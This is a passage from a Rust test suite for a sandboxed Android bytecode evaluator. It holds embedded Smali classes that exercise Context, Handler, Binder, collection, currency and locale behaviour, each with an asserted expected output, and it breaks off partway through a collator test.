    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p0}, Landroid/content/Context;->createDeviceProtectedStorageContext()Landroid/content/Context;
    move-result-object v1
    if-eq v1, p0, :same
    const-string v1, "diff"
    goto :append_same
    :same
    const-string v1, "same"
    :append_same
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p0}, Landroid/content/Context;->isDeviceProtectedStorage()Z
    move-result v1
    if-eqz v1, :dp_false
    const-string v1, "dp-true"
    goto :append_dp
    :dp_false
    const-string v1, "dp-false"
    :append_dp
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p0}, Landroid/content/Context;->getAttributionTag()Ljava/lang/String;
    move-result-object v1
    if-eqz v1, :tag_null
    const-string v1, "tag"
    goto :append_tag
    :tag_null
    const-string v1, "tag-null"
    :append_tag
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p0}, Landroid/content/Context;->getAttributionSource()Landroid/content/AttributionSource;
    move-result-object v1
    if-eqz v1, :src_null
    const-string v1, "src"
    goto :append_src
    :src_null
    const-string v1, "src-null"
    :append_src
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v1
    const-string v2, "android.hardware.x"
    invoke-virtual {v1, v2}, Landroid/content/pm/PackageManager;->hasSystemFeature(Ljava/lang/String;)Z
    move-result v1
    if-eqz v1, :feat_false
    const-string v1, "feat-true"
    goto :append_feat
    :feat_false
    const-string v1, "feat-false"
    :append_feat
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn context_dirs_attribution_and_features_are_modelled() {
    with_smali(&[("ContextModels.smali", CONTEXT_MODELS_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(
            p,
            "Ltest/ContextModels;",
            "probe",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let policy = SandboxPolicy {
            package_override: Some("com.test.ctx".to_owned()),
            ..SandboxPolicy::default()
        };
        let mut sess = SandboxSession::new(p, &lift, None, None, policy);
        let rep = sess.call_with_constructed_args(
            &base_req(
                mid,
                vec![WireValue::Unknown {
                    ty: "Landroid/content/Context;".into(),
                    receiver: false,
                }],
            ),
            &[(0, "Landroid/content/Context;".to_owned())],
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "/data/user/0/com.test.ctx/no_backup|same|dp-false|tag-null|src-null|feat-false"
        );
    })
    .expect("smali test ran");
}

const THREAD_LOCAL_RANDOM_SMALI: &str = r".class public Ltest/LocalRandom;
.super Ljava/lang/Object;

.method public static random()Ljava/util/Random;
    .registers 1
    invoke-static {}, Ljava/util/concurrent/ThreadLocalRandom;->current()Ljava/util/concurrent/ThreadLocalRandom;
    move-result-object v0
    return-object v0
.end method

# The bounded value, or a negative number naming the check that failed.
.method public static probe()I
    .registers 7
    invoke-static {}, Ltest/LocalRandom;->random()Ljava/util/Random;
    move-result-object v0
    invoke-static {}, Ljava/util/concurrent/ThreadLocalRandom;->current()Ljava/util/concurrent/ThreadLocalRandom;
    move-result-object v1
    const/4 v5, -0x1
    if-ne v0, v1, :done
    const/4 v5, -0x2
    instance-of v2, v0, Ljava/util/concurrent/ThreadLocalRandom;
    if-eqz v2, :done
    const/16 v2, 0xa
    const/16 v3, 0x14
    invoke-virtual {v1, v2, v3}, Ljava/util/concurrent/ThreadLocalRandom;->nextInt(II)I
    move-result v4
    const/4 v5, -0x3
    if-lt v4, v2, :done
    if-ge v4, v3, :done
    invoke-virtual {v0}, Ljava/util/Random;->nextInt()I
    invoke-virtual {v0}, Ljava/util/Random;->nextLong()J
    invoke-virtual {v0}, Ljava/util/Random;->nextBoolean()Z
    invoke-virtual {v0}, Ljava/util/Random;->nextDouble()D
    invoke-virtual {v0}, Ljava/util/Random;->nextFloat()F
    :try_start
    const/4 v2, 0x0
    invoke-virtual {v0, v2}, Ljava/util/Random;->nextInt(I)I
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :bounded
    const/4 v5, -0x4
    goto :done
    :bounded
    const/16 v2, 0x64
    invoke-virtual {v0, v2}, Ljava/util/Random;->nextInt(I)I
    move-result v5
    :done
    return v5
.end method
";

#[test]
fn thread_local_random_is_seeded_and_bounded() {
    with_smali(&[("LocalRandom.smali", THREAD_LOCAL_RANDOM_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(p, "Ltest/LocalRandom;", "probe", "()I");
        // No helper session: a call the sandbox does not model is refused.
        let run = || eval_sandbox(p, &lift, None, None, &base_req(mid, Vec::new()));
        let rep = run();
        assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
        let Some(WireValue::Int(n)) = rep.value else {
            panic!("not an int: {rep:?}");
        };
        assert!((0..100).contains(&n), "{n}");
        assert_eq!(run().value, rep.value, "a run repeats");
    })
    .expect("smali test ran");
}

const COMPONENT_APP_SMALI: &str = r#".class public Ltest/ComponentApp;
.super Landroid/app/Application;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .registers 2
    invoke-super {p0, p1}, Landroid/app/Application;->attachBaseContext(Landroid/content/Context;)V
    return-void
.end method

.method public static nameOf(Ljava/lang/Object;)Ljava/lang/String;
    .registers 2
    if-nez p0, :named
    const-string v0, "null"
    return-object v0
    :named
    invoke-virtual {p0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

const COMPONENT_PROVIDER_SMALI: &str = r#".class public Ltest/InitProvider;
.super Landroid/content/ContentProvider;

.field static seen:Ljava/lang/String;

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Landroid/content/ContentProvider;-><init>()V
    invoke-virtual {p0}, Ltest/InitProvider;->getContext()Landroid/content/Context;
    move-result-object v0
    invoke-static {v0}, Ltest/ComponentApp;->nameOf(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    sput-object v0, Ltest/InitProvider;->seen:Ljava/lang/String;
    return-void
.end method

.method public onCreate()Z
    .registers 4
    invoke-virtual {p0}, Ltest/InitProvider;->getContext()Landroid/content/Context;
    move-result-object v0
    invoke-static {v0}, Ltest/ComponentApp;->nameOf(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    sget-object v1, Ltest/InitProvider;->seen:Ljava/lang/String;
    const-string v2, "|"
    invoke-virtual {v1, v2}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v1
    sput-object v1, Ltest/InitProvider;->seen:Ljava/lang/String;
    const/4 v0, 0x1
    return v0
.end method

# As the host runs it: `onCreate` without `attachInfo`.
.method public describe()Ljava/lang/String;
    .registers 2
    invoke-virtual {p0}, Ltest/InitProvider;->onCreate()Z
    sget-object v0, Ltest/InitProvider;->seen:Ljava/lang/String;
    return-object v0
.end method

# As the platform does it.
.method public static attach(Landroid/content/Context;)Ljava/lang/String;
    .registers 3
    new-instance v0, Ltest/InitProvider;
    invoke-direct {v0}, Ltest/InitProvider;-><init>()V
    const/4 v1, 0x0
    invoke-virtual {v0, p0, v1}, Ltest/InitProvider;->attachInfo(Landroid/content/Context;Landroid/content/pm/ProviderInfo;)V
    invoke-virtual {v0, p0, v1}, Ltest/InitProvider;->attachInfo(Landroid/content/Context;Landroid/content/pm/ProviderInfo;)V
    sget-object v0, Ltest/InitProvider;->seen:Ljava/lang/String;
    return-object v0
.end method
"#;

const COMPONENT_ACTIVITY_SMALI: &str = r".class public Ltest/MainActivity;
.super Landroid/app/Activity;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V
    return-void
.end method

.method public describe()Ljava/lang/String;
    .registers 2
    invoke-virtual {p0}, Ltest/MainActivity;->getApplicationContext()Landroid/content/Context;
    move-result-object v0
    invoke-static {v0}, Ltest/ComponentApp;->nameOf(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

#[test]
fn providers_and_activities_reach_the_application() {
    with_smali(
        &[
            ("ComponentApp.smali", COMPONENT_APP_SMALI),
            ("InitProvider.smali", COMPONENT_PROVIDER_SMALI),
            ("MainActivity.smali", COMPONENT_ACTIVITY_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
            let mut call = |class: &str, name: &str, desc: &str, made: &[&str]| {
                let null = || WireValue::Null("Ljava/lang/Object;".into());
                let req = base_req(
                    find_method(p, class, name, desc),
                    made.iter().map(|_| null()).collect(),
                );
                let made: Vec<_> = made.iter().map(|m| (*m).to_owned()).enumerate().collect();
                sess.call_with_constructed_args(&req, &made).response
            };
            let context = "Landroid/content/Context;";
            let attached = call(
                "Ltest/ComponentApp;",
                "attachBaseContext",
                "(Landroid/content/Context;)V",
                &["save_new:app:Ltest/ComponentApp;", context],
            );
            assert_eq!(attached.status, EvalStatus::Void, "{attached:?}");

            let text = "()Ljava/lang/String;";
            let mut check = |class: &str, name: &str, desc: &str, made: &str, want: &str| {
                let rep = call(class, name, desc, &[made]);
                assert_eq!(rep.status, EvalStatus::Returned, "{rep:?}");
                assert_eq!(wire_text(rep.value.as_ref().unwrap()), want);
            };
            let provider = "Ltest/InitProvider;";
            let made = "null|test.ComponentApp";
            check(provider, "describe", text, provider, made);
            // `attachInfo` gives the context, and runs `onCreate` once.
            let attach = "(Landroid/content/Context;)Ljava/lang/String;";
            check(provider, "attach", attach, "reuse:app", made);
            let activity = "Ltest/MainActivity;";
            check(activity, "describe", text, activity, "test.ComponentApp");
        },
    )
    .expect("smali test ran");
}

const MESSAGES_SMALI: &str = r#".class public Ltest/Messages;
.super Landroid/os/Handler;
.implements Landroid/os/Handler$Callback;

.field static log:Ljava/lang/StringBuilder;

.method public constructor <init>(Landroid/os/Looper;)V
    .registers 2
    invoke-direct {p0, p1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V
    return-void
.end method

.method static add(Ljava/lang/Object;)V
    .registers 2
    sget-object v0, Ltest/Messages;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static add(I)V
    .registers 2
    sget-object v0, Ltest/Messages;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public handleMessage(Landroid/os/Message;)V
    .registers 4
    iget v0, p1, Landroid/os/Message;->arg2:I
    if-eqz v0, :awake
    # The looper's own thread can block here.
    const-wide/16 v0, 0x1
    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :awake
    iget v0, p1, Landroid/os/Message;->what:I
    invoke-static {v0}, Ltest/Messages;->add(I)V
    iget v0, p1, Landroid/os/Message;->arg1:I
    invoke-static {v0}, Ltest/Messages;->add(I)V
    iget v0, p1, Landroid/os/Message;->arg2:I
    invoke-static {v0}, Ltest/Messages;->add(I)V
    iget-object v0, p1, Landroid/os/Message;->obj:Ljava/lang/Object;
    invoke-static {v0}, Ltest/Messages;->add(Ljava/lang/Object;)V
    return-void
.end method

.method public handleMessage(Landroid/os/Message;)Z
    .registers 3
    const-string v0, "callback"
    invoke-static {v0}, Ltest/Messages;->add(Ljava/lang/Object;)V
    iget v0, p1, Landroid/os/Message;->what:I
    invoke-static {v0}, Ltest/Messages;->add(I)V
    const/4 v0, 0x1
    return v0
.end method

.method public static run()Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    sput-object v0, Ltest/Messages;->log:Ljava/lang/StringBuilder;

    # A handler of the main looper gets its message at once, as with `post`.
    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;
    move-result-object v0
    new-instance v1, Ltest/Messages;
    invoke-direct {v1, v0}, Ltest/Messages;-><init>(Landroid/os/Looper;)V
    const/4 v2, 0x1
    invoke-virtual {v1, v2}, Ltest/Messages;->obtainMessage(I)Landroid/os/Message;
    move-result-object v3
    const/4 v2, 0x5
    iput v2, v3, Landroid/os/Message;->arg1:I
    const-string v2, "a;"
    iput-object v2, v3, Landroid/os/Message;->obj:Ljava/lang/Object;
    invoke-virtual {v3}, Landroid/os/Message;->sendToTarget()V
    :again
    invoke-virtual {v1, v3}, Ltest/Messages;->sendMessage(Landroid/os/Message;)Z
    :again_end
    .catch Ljava/lang/IllegalStateException; {:again .. :again_end} :in_use
    const-string v2, "wrong"
    return-object v2
    :in_use

    # The callback takes the message of a plain `Handler`.
    new-instance v4, Landroid/os/Handler;
    invoke-direct {v4, v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;Landroid/os/Handler$Callback;)V
    const/4 v2, 0x2
    invoke-virtual {v4, v2}, Landroid/os/Handler;->sendEmptyMessage(I)Z

    # A looper on its own thread: by time, without the removed one.
    new-instance v5, Landroid/os/HandlerThread;
    const-string v2, "messages"
    invoke-direct {v5, v2}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V
    invoke-virtual {v5}, Landroid/os/HandlerThread;->start()V
    invoke-virtual {v5}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;
    move-result-object v0
    new-instance v1, Ltest/Messages;
    invoke-direct {v1, v0}, Ltest/Messages;-><init>(Landroid/os/Looper;)V
    const/4 v2, 0x7
    const-wide/16 v6, 0xa
    invoke-virtual {v1, v2, v6, v7}, Ltest/Messages;->sendEmptyMessageDelayed(IJ)Z
    const/4 v2, 0x3
    const/4 v3, 0x4
    const/4 v4, 0x6
    const-string v8, ";b;"
    invoke-virtual {v1, v2, v3, v4, v8}, Ltest/Messages;->obtainMessage(IIILjava/lang/Object;)Landroid/os/Message;
    move-result-object v3
    const-wide/16 v6, 0x32
    invoke-virtual {v1, v3, v6, v7}, Ltest/Messages;->sendMessageDelayed(Landroid/os/Message;J)Z
    const-string v8, "c"
    const/16 v2, 0x8
    invoke-virtual {v1, v2, v8}, Ltest/Messages;->obtainMessage(ILjava/lang/Object;)Landroid/os/Message;
    move-result-object v3
    const-wide/16 v6, 0x14
    invoke-virtual {v1, v3, v6, v7}, Ltest/Messages;->sendMessageDelayed(Landroid/os/Message;J)Z
    const-string v2, ";"
    invoke-static {v2}, Ltest/Messages;->add(Ljava/lang/Object;)V
    const/4 v2, 0x7
    invoke-virtual {v1, v2}, Ltest/Messages;->hasMessages(I)Z
    move-result v3
    invoke-static {v3}, Ltest/Messages;->add(I)V
    invoke-virtual {v1, v2}, Ltest/Messages;->removeMessages(I)V
    invoke-virtual {v1, v2}, Ltest/Messages;->hasMessages(I)Z
    move-result v3
    invoke-static {v3}, Ltest/Messages;->add(I)V
    const-string v2, ";"
    invoke-static {v2}, Ltest/Messages;->add(Ljava/lang/Object;)V
    const-wide/16 v6, 0x64
    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    invoke-virtual {v5}, Landroid/os/HandlerThread;->quit()Z
    invoke-virtual {v5}, Landroid/os/HandlerThread;->join()V

    sget-object v0, Ltest/Messages;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn handlers_obtain_send_and_remove_messages() {
    assert_eq!(
        run_text("Ltest/Messages;", MESSAGES_SMALI),
        "150a;callback2;10;800c346;b;"
    );
}

const ROUNDING_SMALI: &str = r#".class public Ltest/Rounding;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-static {}, Ljava/math/RoundingMode;->values()[Ljava/math/RoundingMode;
    move-result-object v1
    array-length v2, v1
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/4 v3, 0x0
    :next
    if-ge v3, v2, :done
    const-string v4, ","
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    aget-object v4, v1, v3
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    add-int/lit8 v3, v3, 0x1
    goto :next
    :done
    const-string v4, "HALF_UP"
    invoke-static {v4}, Ljava/math/RoundingMode;->valueOf(Ljava/lang/String;)Ljava/math/RoundingMode;
    move-result-object v4
    invoke-virtual {v4}, Ljava/math/RoundingMode;->ordinal()I
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # The one object of the constant.
    sget-object v5, Ljava/math/RoundingMode;->HALF_UP:Ljava/math/RoundingMode;
    if-ne v4, v5, :other
    invoke-virtual {v5}, Ljava/math/RoundingMode;->name()Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :other
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn rounding_mode_is_an_enum_without_the_helper() {
    assert_eq!(
        run_text("Ltest/Rounding;", ROUNDING_SMALI),
        "8,UP,DOWN,CEILING,FLOOR,HALF_UP,HALF_DOWN,HALF_EVEN,UNNECESSARY4HALF_UP"
    );
}

const REGION_SMALI: &str = r#".class public Ltest/Region;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 2
    const-string v0, "en-150"
    invoke-static {v0}, Ljava/util/Locale;->forLanguageTag(Ljava/lang/String;)Ljava/util/Locale;
    move-result-object v0
    invoke-virtual {v0}, Ljava/util/Locale;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn language_tags_have_numeric_regions() {
    assert_eq!(run_text("Ltest/Region;", REGION_SMALI), "en_150");
}

const BINDER_SMALI: &str = r#".class public Ltest/Bind;
.super Landroid/os/Binder;
.implements Landroid/os/IInterface;

.method public constructor <init>()V
    .registers 2
    invoke-direct {p0}, Landroid/os/Binder;-><init>()V
    const-string v0, "test.IBind"
    invoke-virtual {p0, p0, v0}, Ltest/Bind;->attachInterface(Landroid/os/IInterface;Ljava/lang/String;)V
    return-void
.end method

.method public asBinder()Landroid/os/IBinder;
    .registers 1
    return-object p0
.end method

.method public static run()Ljava/lang/String;
    .registers 4
    new-instance v0, Ltest/Bind;
    invoke-direct {v0}, Ltest/Bind;-><init>()V
    const-string v1, "test.IBind"
    invoke-interface {v0, v1}, Landroid/os/IBinder;->queryLocalInterface(Ljava/lang/String;)Landroid/os/IInterface;
    move-result-object v1
    if-ne v0, v1, :wrong
    const-string v1, "test.IOther"
    invoke-interface {v0, v1}, Landroid/os/IBinder;->queryLocalInterface(Ljava/lang/String;)Landroid/os/IInterface;
    move-result-object v1
    if-nez v1, :wrong
    # A token has no descriptor and no interface.
    new-instance v2, Landroid/os/Binder;
    invoke-direct {v2}, Landroid/os/Binder;-><init>()V
    invoke-virtual {v2}, Landroid/os/Binder;->getInterfaceDescriptor()Ljava/lang/String;
    move-result-object v1
    if-nez v1, :wrong
    invoke-virtual {v2, v0}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v1
    if-nez v1, :wrong
    invoke-virtual {v0}, Ltest/Bind;->getInterfaceDescriptor()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :wrong
    const-string v0, "wrong"
    return-object v0
.end method
"#;

#[test]
fn a_binder_answers_with_its_attached_interface() {
    assert_eq!(run_text("Ltest/Bind;", BINDER_SMALI), "test.IBind");
}

const SKELETON_SMALI: &str = r#".class public Ltest/Bag;
.super Ljava/util/AbstractCollection;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/util/AbstractCollection;-><init>()V
    return-void
.end method

.method public size()I
    .registers 2
    const/4 v0, 0x1
    return v0
.end method

.method public contains(Ljava/lang/Object;)Z
    .registers 3
    const/4 v0, 0x1
    return v0
.end method

# The iterator asks `isEmpty`, which must not ask for an iterator.
.method public iterator()Ljava/util/Iterator;
    .registers 2
    invoke-virtual {p0}, Ltest/Bag;->isEmpty()Z
    move-result v0
    if-nez v0, :empty
    const-string v0, "x"
    invoke-static {v0}, Ljava/util/Collections;->singletonList(Ljava/lang/Object;)Ljava/util/List;
    move-result-object v0
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;
    move-result-object v0
    return-object v0
    :empty
    const/4 v0, 0x0
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 4
    new-instance v0, Ltest/Bag;
    invoke-direct {v0}, Ltest/Bag;-><init>()V
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ltest/Bag;->toArray()[Ljava/lang/Object;
    move-result-object v2
    array-length v2, v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # The app's `contains` decides.
    const-string v2, "y"
    invoke-static {v2}, Ljava/util/Collections;->singletonList(Ljava/lang/Object;)Ljava/util/List;
    move-result-object v2
    invoke-virtual {v0, v2}, Ltest/Bag;->containsAll(Ljava/util/Collection;)Z
    move-result v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn inherited_collection_members_call_what_java_calls() {
    assert_eq!(run_text("Ltest/Bag;", SKELETON_SMALI), "[x]1true");
}

const CURRENCY_SMALI: &str = r#".class public Ltest/Money;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "PLN"
    invoke-static {v1}, Ljava/util/Currency;->getInstance(Ljava/lang/String;)Ljava/util/Currency;
    move-result-object v2
    invoke-static {v1}, Ljava/util/Currency;->getInstance(Ljava/lang/String;)Ljava/util/Currency;
    move-result-object v3
    if-ne v2, v3, :bad
    invoke-virtual {v2, v3}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v3, "pl-PL"
    invoke-static {v3}, Ljava/util/Locale;->forLanguageTag(Ljava/lang/String;)Ljava/util/Locale;
    move-result-object v3
    invoke-virtual {v2, v3}, Ljava/util/Currency;->getSymbol(Ljava/util/Locale;)Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "usd"
    invoke-static {v1}, Ljava/util/Currency;->getInstance(Ljava/lang/String;)Ljava/util/Currency;
    move-result-object v2
    invoke-virtual {v2}, Ljava/util/Currency;->getCurrencyCode()Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/util/Currency;->getSymbol()Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_start
    const-string v1, "US1"
    invoke-static {v1}, Ljava/util/Currency;->getInstance(Ljava/lang/String;)Ljava/util/Currency;
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :caught
    :bad
    const-string v0, "wrong"
    return-object v0
    :caught
    move-exception v1
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn currencies_are_one_object_per_code() {
    assert_eq!(run_text("Ltest/Money;", CURRENCY_SMALI), "truePLNzłUSD$");
}

const OWN_LIST_SMALI: &str = r#".class public Ltest/Own;
.super Ljava/util/AbstractList;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/util/AbstractList;-><init>()V
    return-void
.end method

.method public size()I
    .registers 2
    const/4 v0, 0x1
    return v0
.end method

.method public get(I)Ljava/lang/Object;
    .registers 3
    const-string v0, "x"
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 5
    new-instance v0, Ltest/Own;
    invoke-direct {v0}, Ltest/Own;-><init>()V
    invoke-static {v0}, Ljava/util/Collections;->unmodifiableList(Ljava/util/List;)Ljava/util/List;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-interface {v0}, Ljava/util/List;->size()I
    move-result v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const/4 v2, 0x0
    invoke-interface {v0, v2}, Ljava/util/List;->get(I)Ljava/lang/Object;
    move-result-object v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-interface {v0, v2}, Ljava/util/List;->contains(Ljava/lang/Object;)Z
    move-result v3
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-static {v2}, Ljava/util/Collections;->singletonList(Ljava/lang/Object;)Ljava/util/List;
    move-result-object v2
    invoke-interface {v0, v2}, Ljava/util/List;->equals(Ljava/lang/Object;)Z
    move-result v3
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-interface {v0}, Ljava/util/List;->hashCode()I
    move-result v3
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;
    move-result-object v3
    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v3
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    sget-object v2, Ljava/util/Collections;->EMPTY_SET:Ljava/util/Set;
    invoke-static {}, Ljava/util/Collections;->emptySet()Ljava/util/Set;
    move-result-object v3
    if-ne v2, v3, :end
    :try_start
    invoke-interface {v0, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z
    :try_end
    .catch Ljava/lang/UnsupportedOperationException; {:try_start .. :try_end} :caught
    goto :end
    :caught
    move-exception v0
    const-string v0, "!"
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// The wrapper asked itself until the depth limit.
#[test]
fn unmodifiable_views_read_an_apps_own_collection() {
    assert_eq!(run_text("Ltest/Own;", OWN_LIST_SMALI), "[x]1xtruetrue151x!");
}

const COLLATOR_SMALI: &str = r#".class public Ltest/Sort;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/text/Collator;Ljava/lang/String;Ljava/lang/String;)V
    .registers 5
    invoke-virtual {p1, p2, p3}, Ljava/text/Collator;->compare(Ljava/lang/String;Ljava/lang/String;)I
    move-result p1
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run(Ljava/lang/String;)Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ljava/util/Locale;
    const-string v2, "pl"
    const-string v3, "PL"
